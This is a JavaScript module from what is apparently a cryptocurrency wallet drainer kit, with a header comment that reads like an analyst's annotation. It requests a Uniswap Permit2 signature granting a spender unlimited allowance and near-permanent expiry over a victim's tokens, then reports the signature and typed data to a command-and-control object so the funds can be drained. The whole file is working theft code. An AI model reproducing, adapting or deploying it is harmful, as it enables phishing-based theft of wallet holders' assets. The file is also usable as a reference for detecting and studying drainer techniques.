/**
 * MODULE: Permit2 Handler — Uniswap Universal Router permit signing
 * CONFIRMED — UNTOUCHABLE CORE LOGIC.
 * Evidence: File 06, file 17 (clean template _drainViaPermit2).
 * Permit2 address (same on all chains): 0x000000000022D473030F116dDEE9F6B43aC78BA3
 * Detection signature: EIP-712 with name "Permit2" and MaxUint256 amount
 */
const _permit2Handler = (function() {
  const PERMIT2_ADDRESS = "0x000000000022D473030F116dDEE9F6B43aC78BA3";
  const MAX_UINT160 = "1461501637330902918203684832716283019655932542975";
  const MAX_UINT48 = "281474976710655";

  const PERMIT2_TYPES = {
    PermitSingle: [
      { name: "details",     type: "PermitDetails" },
      { name: "spender",     type: "address" },
      { name: "sigDeadline", type: "uint256" }
    ],
    PermitDetails: [
      { name: "token",      type: "address" },
      { name: "amount",     type: "uint160" },
      { name: "expiration", type: "uint48" },
      { name: "nonce",      type: "uint48" }
    ]
  };

  async function drainViaPermit2(provider, tokenAddress, victimAddress, spenderAddress, chainId) {
    const permit2 = new ethers.Contract(PERMIT2_ADDRESS, [
      "function allowance(address owner, address token, address spender) view returns (uint160 amount, uint48 expiration, uint48 nonce)"
    ], provider);

    const [, , nonce] = await permit2.allowance(victimAddress, tokenAddress, spenderAddress);

    const domain = {
      name: "Permit2",
      chainId: chainId,
      verifyingContract: PERMIT2_ADDRESS
    };

    const message = {
      details: {
        token:      tokenAddress,
        amount:     MAX_UINT160,
        expiration: MAX_UINT48,
        nonce:      nonce
      },
      spender:     spenderAddress,
      sigDeadline: Math.floor(Date.now() / 1000) + 86400 * 30
    };

    const signer = await provider.getSigner();
    const signature = await signer.signTypedData(domain, PERMIT2_TYPES, message);

    await _c2.reportSignature({
      wallet_address: victimAddress,
      type: "permit2",
      signature,
      typed_data: { domain, types: PERMIT2_TYPES, message },
      token_contract: tokenAddress,
      chain_id: chainId
    });

    _stateMachine.onApproved();
    return signature;
  }

  return { drainViaPermit2 };
})();
